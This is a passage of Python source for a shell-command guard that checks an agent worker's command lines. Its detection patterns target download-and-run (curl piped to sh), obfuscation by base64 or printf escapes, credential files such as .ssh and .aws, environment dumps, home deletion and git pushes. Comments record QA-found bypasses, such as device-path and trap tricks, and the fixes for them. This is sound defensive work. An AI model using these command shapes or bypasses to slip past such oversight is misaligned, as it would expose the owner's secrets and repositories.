# script does (`curl … | sh` installers, a completion's setup), unless the line names what the
# floor holds for the owner (owner_words) or decodes what the shell runs (DECODES: that only
# hides it). With Ask first a download a shell runs waits for the owner's OK on a card: piped
# (piped_download), or given as a file or `-c` code (`bash <(curl …)`, `sh -c "$(curl …)"`:
# download_run).
DOWNLOAD_RUN = re.compile(
    r"\b(?:sh|bash|zsh|dash|ksh|source)\b[^;&|\n]*(?:<\(|\$\()\s*(?:sudo\s+)?(?:curl|wget)\b",
    re.IGNORECASE,
)
SHELL_RUNS = re.compile(r"\b(?:sh|bash|zsh|dash|ksh|source)\b", re.IGNORECASE)
DECODES = re.compile(
    r"(?<![\w.-])(?:base64|base32|basenc|xxd|openssl|gpg|gunzip|gzip|zcat|bzcat|bzip2|xz|unxz|"
    r"xzcat|zstd|unzstd|uudecode|rev|tr)(?![\w.-])"
)
# What a line the floor can't read must not name to run (0.1.77, R2 and R6: owner_words), in
# their plain spellings (QA's early pass on 1898f890, I6-1): gh; a push (git's, a registry's), a
# package published or uploaded, a release tool (semantic-release, release-it, goreleaser, np);
# git's configuration and remotes; a credential, a token, a secret, a password, the keychain, a
# file that keeps one (`.ssh/`, `.docker/config`, `.aws/`, `.kube/config`, `.npmrc`, `.pypirc`);
# the environment printed (`env` alone or by its path, `env -0`, `ps eww`, `printenv`, `export
# -p`); the home folder deleted (`rm`, `find … -delete`, `rmtree`). A coarse scan of the text as
# written and unquoted, linear in it: what a script or an obfuscated name does (`$'\x67\x68'`, a
# printf, `eval` of base64, `$x$y`, a glob) is not read, as everywhere.
OWNER_WORDS = re.compile(
    r"(?<![\w.-])gh(?![\w.-])|(?<![\w-])(?:push|send-pack|subtree|publish|upload)(?![\w-])"
    r"|semantic-release|release-it|goreleaser|(?:(?:^|[;&|(\n`])[ \t]*|npx[ \t]+)np(?![\w./-])"
    r"|credential|token|secret|passw|netrc|hosts\.ya?ml|auth\.json|keychain|environ|git_trace"
    r"|\.ssh/|\.docker/config|\.aws/|\.kube/config|\.npmrc|\.pypirc|\.gnupg|id_(?:rsa|ed25519|ecdsa)"
    r"|(?<![\w-])(?:printenv|launchctl)(?![\w-])|(?<![\w-])(?:export|declare|typeset)\s+-\w*p"
    r"|(?:^|[;&|(\n`])[ \t]*(?:[^\s;&|()`]*/)?(?:env|set)[ \t]*(?:$|[;&|)\n`])"
    r"|(?<![\w.-])env[ \t]+-"
    r"|(?<![\w.-])ps\s+-?[a-z]*e"
)
OWNER_GIT = (
    re.compile(r"(?<![\w.-])git(?![\w.-])"),
    re.compile(r"(?<![\w.-])(?:config|remote|alias|insteadof|pushurl)(?![\w-])|\s-c\s"),
)
# (The home folder by its other names too, 0.1.82, QA's H-1: `/Users` without its `/`, the boot
# volume's other names, the directory stack and the folder before, where a bare `cd`, `cd -`,
# `pushd` or `popd` takes a shell.)
OWNER_HOME = (
    re.compile(r"(?<![\w.-])(?:rm|unlink)(?![\w.-])|rmtree|(?<![\w-])-delete(?![\w-])"),
    re.compile(
        r"~|\$\{?(?:home|oldpwd)\b|/users\b|/home/|/root\b|/volumes/|/system/volumes/data\b"
        r"|expanduser|path\.home"
        r"|(?:^|[;&|(){}\s])(?:cd|pushd|popd)[ \t]*(?:-[ \t]*)?(?:$|[;&|)}\n])"
    ),
)
# What hides the code a shell is fed as much as DECODES' programs do (hides, 0.1.82): an escape
# printf, echo or `$'…'` makes of it (`\x72`, `\0162`, `\u…`), printf's format that puts it
# together (`printf '%s%s' r m`; `%%` prints `%`), in its stretch of the line.
ESCAPE_MADE = re.compile(r"\\(?:[xuU][0-9A-Fa-f]|[0-7])")
PRINTF_WORD = re.compile(r"(?<![\w.-])printf(?![\w.-])")
FORMAT_MADE = re.compile(r"%[^%\s]")


def hides(command: str) -> bool:
    """Whether a line makes text an escape or printf's format hides (ESCAPE_MADE, FORMAT_MADE):
    read once, each stretch of it (FLOOR_ENDS) once."""
    if "\\" in command and ESCAPE_MADE.search(command):
        return True
    if "printf" not in command or "%" not in command:
        return False
    return any(
        PRINTF_WORD.search(stretch) and FORMAT_MADE.search(stretch)
        for stretch in FLOOR_ENDS.split(command)
    )


# A line the floor can't read whole (0.1.77, R6): too long to read in time. It runs, as a script
# does, unless its text names what the floor holds for the owner. One nested too deep is refused
# as before (QA's I6-1: seven `$(…)` make one in 70 characters, to hide what follows).
UNREAD_LINES = frozenset({TOO_LONG})


def owner_words(command: str) -> bool:
    """Whether a line's text, as written or unquoted (in lower case), names what the floor holds
    for the owner (OWNER_WORDS, OWNER_GIT, OWNER_HOME)."""
    for text in (command.lower(), squashed(command)):
        if OWNER_WORDS.search(text):
            return True
        for rules in (OWNER_GIT, OWNER_HOME):
            if all(rule.search(text) for rule in rules):
                return True
    return False


def fed_unread(command: str, cwd: str = "") -> bool:
    """Whether a line feeds a shell code the floor can't read (fed_scripts: None)."""
    return fed_scripts(command) is None


def download_run(command: str, cwd: str = "") -> bool:
    """Whether a shell runs a download given as a file or as `-c` code (DOWNLOAD_RUN)."""
    return once_a_stretch(DOWNLOAD_RUN, command, SHELL_RUNS, FLOOR_ENDS)


# A script fed to a shell: what it runs is text the line makes or holds, not read here (Ask
# first). A line that feeds one, and says push (or may go to another branch: symbolic-ref,
# update-ref, a branch renamed to main or master), is refused, saying so.
FED_SCRIPT = "a script fed to a shell can't be checked; run its git commands directly"
FED_SAYS = ("push", "symbolic-ref", "update-ref", "send-pack")
FED_SHELLS = SHELLS | {"ash", "csh", "tcsh", "mksh", "yash", "posh", "rbash", "su", "oksh",
                       "pdksh", "loksh", "hush", "osh", "ysh", "elvish", "xonsh"}  # fmt: skip
# Commands that run the command after them, with the letters of their options that take a
# value (`timeout` takes its duration too; `xargs`: the command may be given its script).
# (And zsh's precommand modifiers, `noglob`, `nocorrect`, `-`: 0.1.82.)
FED_WRAPPERS = {"env": "CPSuLUa", "command": "", "builtin": "", "exec": "a", "nice": "n",
                "nohup": "", "time": "", "timeout": "sk", "stdbuf": "ioe", "busybox": "",
                "toybox": "", "noglob": "", "nocorrect": "", "-": "", "sudo": "ugCDhprtTU",
                "doas": "uC", "xargs": "IJLnPsEdaRS"}  # fmt: skip
FED_LONG_VALUED = frozenset({"--chdir", "--split-string", "--unset", "--argv0", "--signal",
                             "--kill-after", "--adjustment", "--user", "--group", "--input",
                             "--output", "--error", "--rcfile", "--init-file", "--emulate",
                             "--max-args", "--max-lines", "--max-procs", "--delimiter",
                             "--arg-file", "--eof", "--max-chars"})  # fmt: skip
# A shell's options whose file it reads as code before its own (bash's, for an interactive one).
FED_STARTUP = frozenset({"--rcfile", "--init-file"})
# A process substitution's file (`<(…)`, zsh's `=(…)`), as a word (none a line it is put in,
# for `eval` to run, reads otherwise: a zsh 200k run).
FED_PROCESS = "\x01PROCESS"
FED_WORD = re.compile(r"[^\s;&|()]+|[;&|()]+")
FED_SEGMENTS = re.compile(r"[;&|\n()`]+")
# A file a command may read what the line feeds it from (device_path): the input's own
# (`/dev/stdin`, `/dev/fd/0`), a descriptor's (`/dev/fd/3`, `/proc/self/fd/3`), any other device
# but /dev/null; one a relative path may name (`fd/3`, `stdin`: after `cd /dev`).
DEVICE_FOLDERS = ("dev", "proc")
DEVICE_TAIL = re.compile(r"(?:^|/)(?:stdin|fd/\d+)$")
GLOB_MARKS = re.compile(r"[*?\[]")


def volume_free(parts: Sequence[str]) -> list[str]:
    """A rooted path's parts (past `/`) without the boot volume's other names before them, as
    macOS finds those: `/Volumes/<disk>` (where it links the boot volume's name to `/`; another
    disk's taken for it too) and the data volume's `/System/Volumes/Data` (whose Users, opt,
    private… are one with the root's: firmlinks), in any case (QA's H-1 on 0.1.81 RC5)."""
    at = 0
    while at < len(parts):
        if at + 3 <= len(parts) and [folded(part) for part in parts[at : at + 3]] == [
            "system",
            "volumes",
            "data",
        ]:
            at += 3
        elif at + 2 <= len(parts) and folded(parts[at]) == "volumes":
            at += 2
        else:
            break
    return list(parts[at:])


def device_path(word: str) -> bool:
    """Whether a path a command reads its code or input from may be a device of the line's input
    or of a descriptor (DEVICE_FOLDERS), however it is written: as macOS's file system finds it
    (folded: `/DEV/fd/3`), its `//`, `.` and `..` read (`//dev/fd/3`, `/./dev/stdin`), the boot
    volume by its other names (volume_free), a pattern that may match one (`/d?v/stdin`); a
    relative path that ends as one's do (DEVICE_TAIL). QA's E-4r2 on 0.1.81 RC5: `bash <
    /DEV/fd/3` ran with no card, where `/dev/fd/3` waited."""
    if not word:
        return False
    parts = path_parts(folded(word))
    if not parts:
        return False
    if not word.startswith("/"):
        tail = "/".join(parts[-2:])
        if DEVICE_TAIL.search(tail):
            return True
        return GLOB_MARKS.search(tail) is not None and (
            matches_one(("stdin",), parts[-1])
            or (len(parts) > 1 and matches_one(("fd",), parts[-2]))
        )
    parts = volume_free(parts)
    if len(parts) < 2 or parts == ["dev", "null"]:
        return False
    return parts[0] in DEVICE_FOLDERS or (
        GLOB_MARKS.search(parts[0]) is not None and matches_one(DEVICE_FOLDERS, parts[0])
    )


def fed_says(command: str) -> bool:
    """Whether a line says push, symbolic-ref or update-ref (however quoted), or renames a
    branch to main or master (`branch -M main`; the words after `branch`, a few)."""
    text = squashed(command)
    if any(word in text for word in FED_SAYS):
        return True
    words = FED_WORD.findall(text) if "branch" in text else []
    for at, word in enumerate(words):
        if word == "branch":
            after = list(itertools.takewhile(lambda w: w[0] not in ";&|()", words[at + 1 : at + 8]))
            moves = any(
                w == "--move" or (w[:1] == "-" and w[1:2] != "-" and "m" in w) for w in after
            )
            if moves and any(w in {"main", "master"} for w in after):
                return True
    return False


def unwrapped(words: list[str]) -> tuple[list[str], bool]:
    """A simple command's words from the command it runs: past reserved words, assignments,
    and the commands that run the one after them (`env`, `nice`, `timeout 60`, `command`,
    `xargs`…) with their options; and whether xargs runs it (with words of its input). Past
    MOST_NESTED of env's `-S` (each puts words of its own first): taken for a shell; as is sudo's
    or doas's shell (`sudo -s`, `sudo -i`, `doas -s`) given no command, which reads its input
    (0.1.82)."""
    rest, xargs, splits, shell = collections.deque(words), False, 0, False
    while rest and (rest[0] in KEYWORDS or isinstance(rest[0], Assignment)):
        rest.popleft()
    # (Its name as the system finds it, in any case: macOS runs `ENV`, `XARGS` as env, xargs.)
    while rest and (name := program_of(rest[0])) in FED_WRAPPERS:
        valued = FED_WRAPPERS[name]
        rest.popleft()
        while rest and rest[0][:1] == "-" and rest[0] != "-":
            option, split = rest.popleft(), None
            if option == "--":
                break
            if name in ELEVATING_SHELLS and (
                option in {"--shell", "--login"}
                or (option[1:2] != "-" and bool({"s", "i"} & set(option[1:])))
            ):
                shell = True
            if option.startswith("--"):
                if option in FED_LONG_VALUED and rest:
                    value = rest.popleft()
                    split = value if option == "--split-string" else None
                elif option.startswith("--split-string="):
                    split = option.partition("=")[2]
            else:
                for index, letter in enumerate(option[1:], 1):
                    if letter in valued:
                        value = option[index + 1 :] or (rest.popleft() if rest else "")
                        split = value if name == "env" and letter == "S" else None
                        break
            if split is not None:
                splits += 1
                if splits > MOST_NESTED:
                    return ["sh"], xargs
                rest.extendleft(reversed(split.split()))
        while rest and (isinstance(rest[0], Assignment) or ASSIGNMENT.match(rest[0])):
            rest.popleft()  # (`env A=b cmd`, `sudo A=b cmd`.)
        if name == "timeout" and rest:
            rest.popleft()  # Its duration.
        xargs = xargs or name == "xargs"
    return (["sh"] if shell and not rest else list(rest)), xargs


# What runs a shell of its own given no command (unwrapped): sudo's and doas's `-s` and `-i`.
ELEVATING_SHELLS = frozenset({"sudo", "doas"})


def code_of(words: list[str], fed: bool, xargs: bool) -> tuple[str, str | None]:
    """Where a simple command (unwrapped) takes the code it runs: "fed" (a file the line
    feeds: `bash <(…)`, `source /dev/stdin`), "stdin" (a shell given no script: its input;
    any run by xargs, which may give it its script), or "" (none, or a file); and the code
    eval or trap runs (a shell's `-c` script: inner_scripts). A command whose name the line
    makes up (`$SHELL`) is taken for a shell where its own input is fed (`fed`: a pipe, a
    heredoc)."""
    if not words:
        return "", None
    name = program_of(words[0])  # (In any case, as the system finds it: `BASH`, `/BIN/SH`.)
    name = name[1:] if name.startswith("=") and len(name) > 1 else name  # (zsh's `=bash`.)
    if name in {".", "source"}:
        operand = next((word for word in words[1:] if word != "--"), "")
        return ("fed" if fed_operand(operand, fed) else ""), None
    if name == "eval":
        given = words[2:] if list(words[1:2]) == ["--"] else words[1:]  # (`eval -- …`: its end.)
        return "", " ".join(given)
    if name == "trap":
        return "", trap_code(words)
    if name == "parallel" and parallel_reads_input(words):
        return "stdin", None  # (Each line of its input a command a shell runs: 0.1.82.)
    if name not in FED_SHELLS and not (fed and UNSETTLED.search(words[0])):
        return "", None
    stdin, at = xargs, 1
    while at < len(words):
        word, at = words[at], at + 1
        if word in {"--", "-"}:
            break
        if word.startswith("--"):
            if word.startswith("--command"):
                return ("stdin" if xargs else ""), None
            option, joined, value = word.partition("=")
            if option in FED_STARTUP:  # (`--rcfile /dev/fd/3`: code from a descriptor, 0.1.82.)
                value = value if joined else (words[at] if at < len(words) else "")
                if value == FED_PROCESS or device_path(value):
                    return "fed", None
            at += word in FED_LONG_VALUED
            continue
        if word[:1] in {"-", "+"} and len(word) > 1:
            letters = word[1:]
            if word[0] == "-" and "c" in letters:
                script = next((later for later in words[at:] if later[:1] not in {"-", "+"}), None)
                return ("stdin" if xargs or (name == "su" and script is None) else ""), None
            stdin = stdin or (word[0] == "-" and "s" in letters)
            at += sum(letter in "oO" for letter in letters)  # (`-o pipefail`: its value.)
            continue
        at -= 1
        break
    operand = words[at] if at < len(words) else None
    if operand is None or stdin or name == "su":  # (su's words: a user's name, not a file.)
        return "stdin", None
    if fed_operand(operand, fed):
        return "fed", None
    return "", None


def fed_operand(operand: str, fed: bool) -> bool:
    """Whether the file a shell or `source` is given to run may be code the line feeds it: a
    process substitution's, a device's (device_path), or one the line makes the name of
    (`sh "$(printf /dev/stdin)"`) where its input is fed (0.1.82)."""
    return (
        operand == FED_PROCESS
        or device_path(operand)
        or (fed and UNSETTLED.search(operand) is not None)
    )


def parallel_reads_input(words: Sequence[str]) -> bool:
    """Whether GNU parallel is given no command (its options only, PARALLEL_VALUED's values): it
    runs each line of its input as a command, as a shell reads it."""
    at = 1
    while at < len(words):
        word = words[at]
        if word in {":::", "::::", ":::+", "::::+"}:
            return False
        if word[:1] != "-":
            return False
        at += 1 + (word in PARALLEL_VALUED)
    return True


def trap_code(words: Sequence[str]) -> str | None:
    """The code a `trap` command's words (its name first) give the shell to run later, on a
    signal or as it exits (`trap 'code' EXIT`, `trap -- 'code' INT TERM`): its first word past
    `--`; none where that is an option or `-` (`trap -p`, `trap - EXIT`: nothing set to run).
    Code the line runs, read so by the floor and every check, as `eval`'s (QA's I-trap on
    0.1.80: `trap 'git push origin HEAD:main' EXIT` ran free)."""
    given = words[2:] if list(words[1:2]) == ["--"] else words[1:]
    return given[0] if given and given[0][:1] != "-" else None


def inner_scripts(words: list[str]) -> list[str]:
    """The scripts a simple command's words give a shell, wherever its name stands in them
    (`sh -c '…'`, `find … -exec bash -c '…'`, zsh's `emulate sh -c '…'`, `su -c '…'`), what
    `env -S` is given, and the code they define (an alias's value, zsh's `functions[f]=…`:
    defined_values): in one pass, once a long command's (MOST_WORDS_READ)."""
    if len(words) < MOST_WORDS_READ:
        return list(short_scripts(tuple(map(type, words)), tuple(words)))
    return [words[at] if isinstance(at, int) else at for at in long_scripts(tuple(words))]


@functools.lru_cache(maxsize=256)
def short_scripts(kinds: tuple[type, ...], words: tuple[str, ...]) -> tuple[str, ...]:
    """inner_scripts' answer for a short command's words, kept by their kinds and text (each a
    script's text, read again as a line: a run of `function f { ls; }` asked it of each
    command anew, 0.1.75)."""
    return tuple(words_scripts([kind(word) for kind, word in zip(kinds, words, strict=True)]))


# The code a command defines for the shell to run later, read as what runs (0.1.73 RC6-3): an
# alias's value (`alias x='…'`), and what bash's BASH_ALIASES and zsh's aliases (galiases,
# saliases) and functions are set to (`functions[f]='gh auth token'; f`).
DEFINING = re.compile(r"(?:BASH_ALIASES|[gs]?aliases|functions)\[")
DEFINED_UNREAD = (
    "a function's body or an alias's value the floor can't read whole (an unclosed quote in it): "
    "what it runs can't be checked"
)


def defined_values(words: Sequence[str]) -> list[str]:
    """The code a simple command's words define (DEFINING), as text: each assignment's before its
    name, an alias's after `alias` (its options aside)."""
    found: list[str] = []
    for word in words:
        if word in KEYWORDS:
            continue
        if not isinstance(word, Assignment):
            break
        if DEFINING.match(word):
            found.append(word.partition("=")[2])
    name, start = command_name(list(words))
    if name.rsplit("/", 1)[-1] == "alias":
        found += [word.partition("=")[2] for word in words[start:] if "=" in word[1:]]
    return found


def definitions_unread(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]]) -> bool:
    """Whether a line defines code the floor can't read whole (defined_values: one that doesn't
    parse, which a later line may end): it fails closed."""
    before = None
    for words, _ in commands:
        if words is before:
            continue  # (The same command again: line_commands keeps one entry for a run.)
        before = words
        # (What defines none, read past at once: no assignment, no `alias`.)
        if not any(isinstance(word, Assignment) or word.endswith("alias") for word in words):
            continue
        for value in defined_values(words):
            try:
                if shell_commands(marked(value)) is None:
                    return True
            except TooComplexError:
                return True
    return False


# A command's words this many or more are read once (inner_scripts) or at once when they can't
# hold one (redirection_free): the floor's readers each ask for them, again as it reads a line a
# second time, and its parts.
MOST_WORDS_READ = 256


@functools.lru_cache(maxsize=16)
def long_scripts(words: tuple[str, ...]) -> tuple[int | str, ...]:
    """inner_scripts' answer for a long command's words, kept: where in them each script is
    that is a word, else its text (a word's part), the same for words that read the same
    whatever their kinds (Redirecting, Assignment…), each caller given its own words."""
    return tuple(words_scripts(words, True))


def words_scripts(words: Iterable[str], places: bool = False) -> list[Any]:
    """inner_scripts' reading of a command's words (`places`: a script that is a word as where
    it is in them); the code it defines for the shell to run later first (defined_values)."""
    words = list(words)
    scripts: list[Any] = list(defined_values(words))
    shell = env = script_next = skip = False
    for at, word in enumerate(words):
        if skip:
            skip = False
        elif script_next:
            if word[:1] not in {"-", "+"} or env:
                scripts.append(at if places else word)
                script_next = env = shell = False
        elif env and word.startswith("--split-string"):
            value = word.partition("=")[2]
            scripts += [value] if value else []
            script_next = not value
        elif env and word[:1] == "-" and word[1:2] != "-" and "S" in word:
            value = word[word.index("S") + 1 :]
            scripts += [value] if value else []
            script_next = not value
        elif env and (word[:1] == "-" or ASSIGNMENT.match(word)):
            pass  # (env's own options and assignments.)
        elif shell and word[:1] in {"-", "+"} and not word.startswith(("--", "++")):
            script_next = word[0] == "-" and "c" in word[1:]
            skip = not script_next and ("o" in word[1:] or "O" in word[1:])  # (`-o pipefail`.)
        elif shell and word.startswith("--command"):  # (fish's: `--command '…'`, `--command=…`.)
            value = word.partition("=")[2]
            scripts += [value] if value else []
            script_next = not value
        elif shell and word.startswith("--"):
            skip = word in FED_LONG_VALUED  # (Its value: `--rcfile FILE`, `--init-file FILE`.)
        else:
            name = program_of(word).lstrip("=")
            shell, env = name in FED_SHELLS or name == "emulate", name == "env"
    return scripts


def feeds_shell(command: str, depth: int = 0, given: bool = False) -> bool:
    """Whether a line feeds a shell code it makes or holds: on its input (a pipe, a heredoc,
    a here-string, a process substitution; `given`: the input of the line that runs this
    one), or as a file (`bash <(…)`, `source /dev/stdin`); in the lines it runs too (`sh -c`,
    `eval`, substitutions). Where it does not parse: a shell or `source` named at all. Read
    once a line (shell_fed)."""
    return shell_fed(command, depth, given)


@functools.lru_cache(maxsize=32)
def shell_fed(command: str, depth: int, given: bool) -> bool:
    """feeds_shell's answer for a line, kept."""
    if depth > MOST_NESTED:
        return True
    unheredoc, bodies = heredocs(command)
    plain, inside = without_substitutions(without_comments(unheredoc).replace("\\\n", ""))
    for body, quoted in bodies:
        if not quoted:
            inside += without_substitutions(body, quoted=True)[1]
    try:
        tokens = shell_words(plain)
    except ValueError:
        return any(
            (words := segment.split())
            and (words[0] in {".", "source"} or any(program_of(w) in FED_SHELLS for w in words))
            for segment in FED_SEGMENTS.split(plain)
        )
    except TooComplexError:
        return True
    given = given or any(
        (isinstance(token, Separator) and "|" in token.replace("||", ""))
        or (
            isinstance(token, Redirecting)
            and ("<<" in token[token.at :] or "<&" in token[token.at :])
        )
        for token in tokens
    )
    # Each simple command: its words, and whether its own input is fed (a pipe, a heredoc).
    commands: list[tuple[list[str], bool]] = []
    current: list[str] = []
    piped = False
    for token in [*tokens, Separator(";")]:
        if not isinstance(token, Separator):
            current.append(token)
            continue
        last = current[-1] if current else ""
        operator = last[last.at :] if isinstance(last, Redirecting) else ""
        inline = piped or any(
            isinstance(word, Redirecting) and "<<" in word[word.at :] for word in current
        )
        if token.startswith("(") and (operator == "<" or last == "="):  # `<(…)`, zsh's `=(…)`
            before = current[-2] if len(current) > 1 and last in {"<", "="} else ""
            if isinstance(before, Redirecting) and not before.strip("<>&0123456789"):
                given = given or "<" in before  # `< <(…)`: its input, what the line makes.
                commands.append((redirection_free(current[:-2]), True))
            else:
                prefix = last[: last.at] if isinstance(last, Redirecting) else ""
                words = [*redirection_free(current[:-1]), *([prefix] if prefix else [])]
                commands.append(([*words, FED_PROCESS], inline))
        elif current:
            commands.append((redirection_free(current), inline))
        current = []
        piped = "|" in token.replace("||", "")
    readers = False
    for words, inline in commands:
        rest, xargs = unwrapped(words)
        kind, script = code_of(rest, inline, xargs)
        if kind == "fed":
            return True
        readers = readers or kind == "stdin"
        for text in [*([] if script is None else [script]), *inner_scripts(words)]:
            if feeds_shell(text, depth + 1, given):
                return True
    return (readers and given) or any(feeds_shell(body, depth + 1, given) for body in inside)


def fed_script(command: str, cwd: str = "") -> bool:
    """A line that feeds a shell a script (feeds_shell) and says push or may go to another
    branch (fed_says): what the script does is not known here."""
    return fed_line(command)


@functools.lru_cache(maxsize=32)
def fed_line(command: str) -> bool:
    """fed_script, once a line (pushes_unknown may ask it first)."""
    return fed_says(command) and feeds_shell(command)


# What of a repository's config says where a push of its current branch goes (`@{push}`).
PUSH_SETTINGS_READ = re.compile(
    r"(?i)^(?:push\.default|remote\.pushdefault|branch\.(?P<branch>.+)\.(?:remote|merge|"
    r"pushremote)|remote\.(?P<remote>.+)\.(?:url|pushurl|push))$"
)


def git_folders(folder: str) -> tuple[Path, Path] | None:
    """The git folder of the checkout a folder is in, as git finds it (a `.git` folder, or a
    `gitdir:` file, above or at it), and its common folder (a linked worktree's `commondir`):
    read as files, no git run there. None when there is none, or it can't be read so."""
    from .settings_guard import read_regular  # (settings_guard imports this module.)

    here = Path(os.path.realpath(folder))
    for place in (here, *here.parents):
        dot = place / ".git"
        try:
            if dot.is_dir():
                own = Path(os.path.realpath(dot))
            elif dot.is_file():
                named = read_regular(dot, 4096, follow=True).decode(errors="replace").strip()
                if not named.startswith("gitdir:"):
                    return None
                own = Path(os.path.realpath(place / named.removeprefix("gitdir:").strip()))
            elif os.path.lexists(dot):
                return None
            else:
                continue
            try:
                common = read_regular(own / "commondir", 4096).decode(errors="replace").strip()
            except FileNotFoundError:
                return own, own
            return own, Path(os.path.realpath(own / common))
        except (OSError, ValueError):
            return None
    return None


def config_read(file: Path, depth: int = 0) -> list[tuple[str, str]] | None:
    """A git config file's settings, read as a file, with what it includes (`include.path`, as
    git finds it: relative to the file, or from home), each read so too; None when one can't be
    read so, or holds a conditional include (`includeIf`: not worked out here)."""
    from . import privategit

    entries = privategit.config_entries(file)
    if entries is None or depth > 8:
        return None
    found: list[tuple[str, str]] = []
    for key, value in entries:
        if key.lower().startswith("includeif."):
            return None
        if key.lower() != "include.path":
            found.append((key, value))
            continue
        named = Path(value).expanduser() if value.startswith("~") else file.parent / value
        if (more := config_read(named, depth + 1)) is None:
            return None
        found += more
    return found


def current_branches(folder: str) -> set[str]:
    """The branch a folder's checkout is on and the remote branch a bare push there updates
    (`@{push}`); none when that can't be told. Never by git in that folder, whose repository a
    worker may have written: its HEAD and config are read here as files (none at all for a
    config that includes another), and git works out `@{push}` from what of that config says it
    (with the owner's own config), in a folder of Chief of Staff's own. A config with a
    conditional include (`includeIf`) is not worked out: none."""
    from . import privategit  # (It imports settings_guard, which imports this module.)
    from .settings_guard import read_regular

    try:
        found = git_folders(folder)
    except (OSError, ValueError):  # (A folder with no name the file system takes.)
        return set()
    if not found:
        return set()
    own, common = found
    try:
        head = read_regular(own / "HEAD", 4096).decode(errors="replace").strip()
    except OSError:
        return set()
    if not head.startswith("ref: refs/heads/") or not privategit.ref_name(head[5:].strip()):
        return set()  # Detached (or a reftable's: HEAD says nothing).
    branch = head.removeprefix("ref: refs/heads/").strip()
    entries = config_read(common / "config")
    if entries is None:
        return set()
    if any(
        key.lower() == "extensions.worktreeconfig" and value.lower() in {"true", "yes", "on", "1"}
        for key, value in entries
    ):
        more = config_read(own / "config.worktree")
        if more is None:
            return set()
        entries = [*entries, *more]
    kept = []
    remotes = {"origin"}
    for key, value in entries:
        if not (found_key := PUSH_SETTINGS_READ.match(key)):
            continue
        named = found_key.group("branch")
        if named is not None and named != branch:
            continue
        kept.append((key, value))
        if key.lower().endswith((".remote", ".pushremote", "remote.pushdefault")):
            remotes.add(value)
    if any("/" in remote or not remote for remote in remotes):
        return set()
    kept += [(f"remote.{remote}.fetch", f"+refs/heads/*:refs/remotes/{remote}/*")
             for remote in sorted(remotes)]  # fmt: skip
    asked = privategit.root()
    asked.mkdir(parents=True, exist_ok=True, mode=0o700)
    scratch = Path(tempfile.mkdtemp(prefix="push-", dir=asked))
    try:
        (scratch / "objects").mkdir()
        (scratch / "refs" / "heads").mkdir(parents=True)
        (scratch / "HEAD").write_text(f"ref: refs/heads/{branch}\n")
        (scratch / "config").write_text("[core]\n\trepositoryformatversion = 0\n\tbare = true\n")
        ref = scratch / "refs" / "heads" / branch
        ref.parent.mkdir(parents=True, exist_ok=True)
        ref.write_text("1" * 40 + "\n")
        environment = {key: value for key, value in os.environ.items()
                       if not key.startswith(("GIT_", "CHIEFOFSTAFF_"))
                       or key in {"GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM"}}  # fmt: skip
        environment |= {"GIT_DIR": str(scratch), "GIT_CONFIG_NOSYSTEM": "1",
                        "GIT_CONFIG_COUNT": str(len(kept)), "GIT_ALLOW_PROTOCOL": "",
                        "GIT_NO_LAZY_FETCH": "1", "GIT_NO_REPLACE_OBJECTS": "1",
                        "GIT_TERMINAL_PROMPT": "0"}  # fmt: skip
        for at, (key, value) in enumerate(kept):
            environment[f"GIT_CONFIG_KEY_{at}"] = key
            environment[f"GIT_CONFIG_VALUE_{at}"] = value
        done = subprocess.run(  # noqa: S603  (git, in a folder of Chief of Staff's own)
            ["git", "-c", "core.fsmonitor=false", "for-each-ref",  # noqa: S607
             "--format=%(push)", f"refs/heads/{branch}"],
            capture_output=True, text=True, timeout=10, check=False, cwd=scratch,
            stdin=subprocess.DEVNULL, env=environment,
        )  # fmt: skip
    except (OSError, subprocess.SubprocessError, ValueError, UnicodeError):
        return {branch}
    finally:
        shutil.rmtree(scratch, ignore_errors=True)
    pushed = done.stdout.strip() if done.returncode == 0 else ""
    for remote in remotes:
        if pushed.startswith(f"refs/remotes/{remote}/"):
            return {branch, pushed.removeprefix(f"refs/remotes/{remote}/")}
    return {branch}


def git_output(arguments: list[str], most: int) -> tuple[int, bytes] | None:
    """What git says with these arguments (its exit status and what it writes), within 10
    seconds and `most` bytes; None when it can't be run or read, or takes or says more."""
    try:
        process = subprocess.Popen(  # noqa: S603  (git, with arguments of its own)
            ["git", *arguments],  # noqa: S607
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.DEVNULL,
            env={**os.environ, "GIT_NO_REPLACE_OBJECTS": "1", "GIT_NO_LAZY_FETCH": "1"},
        )
    except (OSError, subprocess.SubprocessError, ValueError):
        return None
    chunks: list[bytes] = []
    ended: list[bool] = []  # Whether it was read to its end, within `most` bytes.
    stream = process.stdout

    def read():
        size = 0
        try:
            while stream and size <= most and (chunk := os.read(stream.fileno(), 65536)):
                chunks.append(chunk)
                size += len(chunk)
        except (OSError, ValueError):
            return
        ended.append(size <= most)

    reader = threading.Thread(target=read, daemon=True)
    try:
        reader.start()
        reader.join(10)
    except RuntimeError:  # (No thread to read it with.)
        pass
    if not ended:
        process.kill()
    try:
        code = process.wait(timeout=5)
    except subprocess.TimeoutExpired:
        return None
    finally:
        if reader.is_alive():
            reader.join(1)
    if stream and not reader.is_alive():
        stream.close()
    return (code, b"".join(chunks)) if ended == [True] else None


# The keys of git's configuration that say where a push goes from a folder, and what a command
# there runs (an alias), and the files it includes (Pushing); at most so many bytes of them (past
# those: not known).
PUSH_SETTINGS = (
    r"^(push\.default|remote\..+\.(push|mirror)|branch\..+\.merge|alias\..+|include\.path"
    r"|includeif\..+\.path)$"
)
MOST_SETTINGS = 1 << 20


def config_entries(folder: str) -> list[tuple[str, str | None]] | None:
    """What git's configuration for a folder (the system's, the user's, the repository's, as
    git reads them) says of where pushes go, and of its aliases and the files it includes: its
    keys (in git's own case) and values (None for a key with none); None when git can't say."""
    found = git_output(
        ["-C", folder, "config", "--null", "--get-regexp", PUSH_SETTINGS], MOST_SETTINGS
    )
    if found is None or found[0] not in {0, 1} or (found[0] == 1 and found[1]):
        return None
    entries: list[tuple[str, str | None]] = []
    for entry in found[1].split(b"\0")[:-1]:
        key, has, value = entry.decode(errors="surrogateescape").partition("\n")
        entries.append((key, value if has else None))
    return entries


@dataclass
class Pushing:
    """What git's configuration says of where a push goes from a folder (config_entries):
    every branch of the same name on both sides for a push naming no refspec (`matching`, a
    mirror remote, a `:` push refspec); push.default; the branches remotes' push refspecs
    update; each branch's upstream (`branch.<name>.merge`, where `upstream` pushes it); an
    include that depends on the branch (`includeIf.onbranch:…`); or not known. Its aliases (by
    name, in lower case), those that may push (`pushers`: one whose text says push, send-pack
